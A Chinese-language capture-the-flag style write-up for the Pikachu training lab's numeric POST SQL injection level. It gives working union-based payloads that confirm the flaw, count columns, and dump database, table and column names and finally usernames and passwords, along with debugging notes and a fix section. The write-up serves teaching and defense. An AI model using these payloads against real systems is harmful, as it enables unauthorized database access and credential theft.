# 数字型注入（POST）—— 参数在请求体里的 SQL 注入

- **原理**：后端把下拉框传来的数字**直接拼进 SQL**，外面没有引号包裹（`where id = $id`）。字符型要先闭合引号，数字型不用管引号，直接在数字后面追加条件就能改变查询逻辑。
- **条件**：参数是纯数字、直接拼接、没有 `intval` 之类的类型转换，也没有参数化查询；本关是 **POST**，参数在请求体里而不在 URL 里。
- **适用场景**：形如 `select id,email from member where id = $id` 的查询。考点不在于“能不能查出东西”，而在于先判断 GET/POST 决定改哪里，再用控制变量确认注入，最后摸列数对齐 union。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → 数字型注入(post) |
| 页面 | `/pikachu-master/vul/sqli/sqli_id.php`（下拉框选 userid + 查询按钮） |
| 工具 | Burp Suite 的 Repeater |
| 目标 | 确认注入点 → `order by` 摸列数 → `union` 找回显 → 按「库 → 表 → 字段 → 数据」取数据 |

注意路径里是 `sqli`，不是 `sql`。写错会 404；更稳的做法是从 Pikachu 首页菜单点进去，URL 由页面自动生成。

## 页面功能

页面只有一个下拉框（userid）和一个「查询」按钮，后端 SQL 大致是：

```sql
select id, email from member where id = $id
```

对比字符型注入的写法：

```sql
select id, email from member where id = '$id'
```

字符型需要先闭合单引号再拼条件；数字型没有引号这道门，`id=1 and 1=1` 直接就是合法 SQL。

因为页面用 POST 提交，参数不在地址栏，抓到的请求体形如：

```http
POST /pikachu-master/vul/sqli/sqli_id.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

id=1&submit=%E6%9F%A5%E8%AF%A2
```

其中 `%E6%9F%A5%E8%AF%A2` 就是「查询」两个字的 URL 编码，**不需要改它**。

## 前置知识点

**1. 控制变量判据**

只改附加条件的真假，其他全部不变：

- `id=1 and 1=1` → `where id=1 and 1=1`（真 AND 真）→ 照常查出数据
- `id=1 and 1=2` → `where id=1 and 1=2`（真 AND 假）→ 一行都查不到

两次结果有差异，说明输入被当成 **SQL 代码**执行了，而不是普通数字。这是所有 SQL 注入的通用判据。

**2. 行与列不是一回事**

- 行 = 横着的一条记录；列 = 竖着的一个字段。
- `order by N` 是「按第 N 列排序」，`N` 是列号，不是第几行。
- 测列数的目的：`union` 要求两边列数完全相同，所以必须先知道原查询有几列。

**3. 两步判据不能混**

| 步骤 | 看什么 | 为什么 |
| --- | --- | --- |
| `and 1=1` / `and 1=2` | 看**有没有数据** | 条件真假改变了筛选结果 |
| `order by 1/2/3` | 看**报不报错** | 只改排序，不改筛选，数据不会消失 |

**4. 三个小工具**

- `id=-1`：让前半查询查不到任何行，页面只显示第一行，union 的结果才能顶到可见位置。
- `group_concat()`：把多行结果拼成一行，才能在单个回显位里一次显示所有表名/字段名。
- `Render` vs `Pretty`：Render 是渲染后的页面，判断“有没有数据”只看它；Pretty 是格式化源码，数据在几百行之后，要用 BP 的 Search 定位。

**5. SQL 注入和 CSRF 的本质区别**

- CSRF：靠浏览器**自动带 Cookie** 冒用受害者身份发请求。
- SQL 注入：靠**输入被拼进 SQL 语句**，改变原本的查询逻辑。

两者都不需要“偷密码”，但作用点完全不同：一个在浏览器与服务器之间的信任关系，一个在服务器与数据库之间的语句构造。

## 测试流程

**步骤 0：确认参数位置（POST，不是 GET）**

1. 页面下拉框选一个数字（如 `1`），点「查询」。
2. Burp 抓包 → 右键 Send to Repeater。
3. 之后所有改动都在**请求体**里做，不要动 URL。

初次测试若在地址栏写 `?id=1 and 1=2` 却照样有数据，不代表没有注入——POST 页面根本不读地址栏参数，那次判断要作废。

**步骤 1：确认注入点**

```http
id=1 and 1=1&submit=%E6%9F%A5%E8%AF%A2
id=1 and 1=2&submit=%E6%9F%A5%E8%AF%A2
```

前者 Render 里有 `hello,xxx` / `your email is:...`，后者显示「您输入的userid不存在，请重新输入！」。一真一假有差异 → 数字型注入点确认。

**步骤 2：order by 摸列数**

```http
id=1 order by 1&submit=%E6%9F%A5%E8%AF%A2
id=1 order by 2&submit=%E6%9F%A5%E8%AF%A2
id=1 order by 3&submit=%E6%9F%A5%E8%AF%A2
```

1、2 正常，3 异常 → 列数为 **2 列**（对应原查询的 `select id, email`）。

**步骤 3：union 找回显位**

```http
id=-1 union select 1,2&submit=%E6%9F%A5%E8%AF%A2
```

`-1` 让前半查询为空，`1,2` 与前面列数对齐。页面显示 `hello,1` / `your email is: 2`，说明第 1 位和第 2 位都是回显位。

**步骤 4：查当前库名**

```http
id=-1 union select 1,database()&submit=%E6%9F%A5%E8%AF%A2
```

Render 显示 `hello,1` / `your email is: pikachu` → 库名为 `pikachu`，同时确认第二个位置（`your email is:` 之后）是可控回显位。第一个位置用 `1` 占位即可。

**步骤 5：按「库 → 表 → 字段 → 数据」推进**

始终保持 2 列，把其中一个回显位换成子查询：

- 查表：`information_schema.tables`，条件 `table_schema=database()`，用 `group_concat(table_name)` 一次列出所有表名。
- 查字段：`information_schema.columns`，锁定目标表，回显 `group_concat(column_name)`。
- 取数据：用拿到的字段名，从目标表 `select` 出账号密码。

## Payload

| 目的 | 请求体（`&submit=%E6%9F%A5%E8%AF%A2` 省略） | 预期现象 |
| --- | --- | --- |
| 基准 | `id=1` | 正常回显一条记录 |
| 真条件 | `id=1 and 1=1` | 正常回显 |
| 假条件 | `id=1 and 1=2` | 「您输入的userid不存在」 |
| 测列数 | `id=1 order by 1` / `2` / `3` | 前两个正常，第三个异常 → 2 列 |
| 找回显位 | `id=-1 union select 1,2` | `hello,1` / `your email is: 2` |
| 当前库 | `id=-1 union select 1,database()` | `pikachu` |
| 表名 | `id=-1 union select 1,group_concat(table_name) from information_schema.tables where table_schema=database()` | 逗号分隔的表名 |
| 字段名 | `id=-1 union select 1,group_concat(column_name) from information_schema.columns where table_name=0x7573657273` | 目标表的所有字段 |
| 取数据 | `id=-1 union select 1,group_concat(username,0x3a,password) from users` | `用户名:密码` 列表 |

说明：`0x7573657273` 是 `users` 的十六进制写法，用来避开单引号（数字型上下文里写字符串常量比较别扭）；实际表名以步骤 5 回显为准。

## 操作步骤

1. 打开 `/vul/sqli/sqli_id.php`，下拉选 `1`，点查询，确认页面正常回显。
2. Burp 抓这条 POST，Send to Repeater，确认请求体是 `id=1&submit=%E6%9F%A5%E8%AF%A2`。
3. 依次改 `id` 为 `1 and 1=1` / `1 and 1=2`，看 Render 差异，确认注入点。
4. 用 `order by 1/2/3` 确定列数为 2。
5. `id=-1 union select 1,2` 确认回显位，再换 `database()` 拿库名。
6. 依次查表名、字段名，最后 `group_concat` 取出账号密码。

## 踩坑记录

1. **路径敲错**：`vul/sql/sql_id.php` 少了个 `i` 会 404，正确是 `vul/sqli/sqli_id.php`，最好从首页菜单点进去。
2. **把“查得出数据”当成“能注入”**：能查出东西只说明参数被拿去查库（必要条件）；能注入要看到输入被当成 SQL 代码执行，必须用真假条件对比。
3. **“浏览器执行”说法不对**：执行 SQL 的是服务器/数据库，不是浏览器；也不是只看拉不拉得出，要看追加的条件有没有被执行。
4. **误判 GET 型**：地址栏写 `?id=1 and 1=2` 仍有数据，一度以为过滤了；真相是这题 POST，地址栏参数压根不生效。
5. **Pretty 里找不到数据就以为没变**：Pretty 是 HTML 源码，数据在几百行之后。判断有没有数据只看 Render，或在 Pretty 里用 BP Search 搜 `hello`。
6. **order by 时 Render 只有下拉框没数据**：不是列数问题，是请求没进查询分支——`Content-Length` 没同步或 `&submit=` 被破坏。改请求体只动 `id=` 后的值。
7. **`union select database()` 报列数不一致**：`SELECT statements have a different number of columns` 是提示原查询 2 列，必须给 2 个表达式，如 `union select 1,database()`。
8. **行和列搞混**：以为 order by 是“第几行”，实际是“第几列”，测列数是为了 union 对齐。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 改了 id 但服务端像没反应 | 确认改的是请求体而不是 URL；检查 `Content-Length` 是否自动同步 |
| Render 里下拉框在、数据没了 | `&submit=` 被破坏或参数拼接不合法，只改 `id=` 的值 |
| Pretty 搜不到数据 | 数据在源码很后面，用 BP Search 搜 `hello`，或直接看 Render |
| union 报列数不一致 | 表达式个数与原查询列数不等，补 `1` 占位 |
| union 有结果但页面看不到 | 没加 `id=-1`，页面只显示第一行，前半查询的结果把 union 顶掉了 |
| 表名/字段名只显示一部分 | 没用 `group_concat`，多行结果只回了第一行 |

## 疑问与解决全记录

| # | 当时的疑问 | 解答与解决方式 |
| --- | --- | --- |
| 1 | 数字型注入的思路是什么？ | 四步：找纯数字参数 → 真假条件确认注入点 → order by 摸列数 → union 对齐列数取数据。 |
| 2 | 访问 `vul/sql/sql_id.php?id=1` 报 404 | 路径敲错两处 `i`，正确为 `vul/sqli/sqli_id.php`；更稳是从首页菜单点进去。 |
| 3 | 为什么注入 `id=1`？ | `id=1` 本身不是注入，是页面正常查询（用户编号 1，第一条记录，有回显便于对照）。这个页面只接收 `id`，注入点只能在 `id` 后面。 |
| 4 | 发现 id 能拉出东西，就是可以注入对吧？ | 不对。能拉出东西 = 参数被拿去查数据库（必要条件）；能注入 = 输入被拼进 SQL 当代码执行，需真假条件对比才能确认。 |
| 5 | 是不是输入 id 看浏览器执不执行拉东西？ | 两个词要换：不是「浏览器执行」，是服务器/数据库执行；也不只看「拉不拉得出」，要看追加的条件有没有被执行。 |
| 6 | 为什么用 id 查？ | 后端代码只拿 `id` 拼进 SQL，别的参数服务器不理。换一道题可能是 `username`、`keyword`、`category_id`，判断方法一样：哪个参数变了回显会跟着变。 |
| 7 | 用 id 查库，用真假命令判断是不是把话当命令执行？ | 思路对，两处措辞修正：是「真假条件」而非「真假命令」；是「被数据库当成 SQL 执行」而非「进入数据库」。 |
| 8 | `?id=1 and 1=2` 还是可以（有数据） | 最初以为是 GET 型。要区分「页面能打开」和「用户数据那块是否消失」；后来确认这题是 POST 型，地址栏参数不生效，此条判断作废。 |
| 9 | 为什么真假条件能检验？我需要知道吗？ | 控制变量：只改条件真假，有差异即证明输入被当成 SQL 执行。这是所有 SQL 注入的通用判据，必须理解。 |
| 10 | 为什么用 `1=1` / `1=2`？ | 恒真/恒假，与表中数据无关，最干净可靠。 |
| 11 | 「从 1 加到报错，前一个就是列数」为什么？不查第二行第几个吗？ | 混淆了行与列：行=横着一条记录，列=竖着一个字段。`order by N` 的 N 是第 N 列，不是第几行。测列数是为了 union 对齐。 |
| 12 | 不应该是查到有数据的地方吗？为什么查到无数据就停？ | 把两步判据写串了。第 1 步 `and 1=1/1=2` 看有没有数据；第 2 步 `order by N` 不改筛选条件，只看报不报错，数据不会消失。 |
| 13 | 截图显示是「数字型注入(post)」，地址栏没有 `?id=1` | 重大转折：这题是 POST 型，参数在请求体不在 URL。此前所有地址栏 `?id=` 的测试全部作废，改为抓 POST → Send to Repeater → 改请求体里的 id。 |
| 14 | `id=1 and 1=2` 右侧还是正常数据；`id=2` 也没变 | 排除 `submit` 不用改、`Content-Length` 与请求体匹配、请求确实发出（200 OK）。 |
| 15 | 为什么 Pretty 里找不到数据？ | Pretty 是 HTML 源码视图，数据行在几百行之后（前面全是 head/CSS）。用 Response 下方的 BP Search 搜 `hello`，或切 Render 看渲染结果。 |
| 16 | Render 里看到 `hello,allen` / `your email is: widoos` | `id=2` 生效，改动确实发出去了，之前是看 Pretty 前 40 行误判「没变化」。 |
| 17 | `id=1 and 1=2` 的 Render 显示「您输入的userid不存在」 | 注入点确认成功。 |
| 18 | `order by 1` 时 Render 只有下拉框、没数据 | 不是列数问题，是请求没进查询分支：`Content-Length` 未同步或 `&submit=` 被破坏。改请求体时只动 `id=` 后的值，别碰 `&submit=`。 |
| 19 | 为什么 `order by 1` 在 Pretty 里看不到？ | 同上：Pretty 搜不到需定位；有没有数据只看 Render。 |
| 20 | `order by 3` 就没有了 | `order by 1`、`2` 正常、`3` 异常 → 列数为 2。 |
| 21 | `union select database()` 报 `SELECT statements have a different number of columns` | union 两边列数必须相等。原查询 2 列，只写 1 个表达式不够，补全为 `union select 1,database()` 或 `union select database(),2`。 |
| 22 | `id=-1 union select 1,database()` 显示 `hello,1` / `your email is: pikachu` | 注入成功，拿到库名 `pikachu`，确认第二个位置是回显位。 |

## 原理总结

1. **先定位置，再定注入**：参数在 URL 还是请求体，决定了你在哪改。看页面提交方式，别凭关卡名字猜。
2. **数字型省掉闭合**：没有引号，`and`、`order by`、`union` 直接接在数字后就是合法 SQL；字符型必须先闭合单引号。
3. **控制变量是唯一判据**：`and 1=1` 与 `and 1=2` 的差异，证明输入被当作代码而非数据。
4. **列数决定 union 能否成功**：`order by` 探列 → `union select` 补齐列数 → `id=-1` 让结果可见。
5. **多行变一行**：`group_concat` 把表名、字段名、账号密码压缩到一个回显位，是手注最实用的函数。

## 修复方案

1. **参数化查询（首选）**：用 PDO 预处理或 mysqli 的 `bind_param`，让输入永远只当数据，不当语句。
2. **强制类型转换**：`$id = intval($_POST['id']);` 或 `(int)` 强转，从源头断掉拼接。
3. **白名单校验**：`preg_match('/^\d+$/', $id)`，不符合直接拒绝。
4. **关闭详细报错**：统一错误页，避免 `different number of columns` 这类信息泄露列数。
5. **数据库最小权限**：业务账号只授予所需表的读写权限，降低注入成功后的影响面。

- **Flag**：`________`
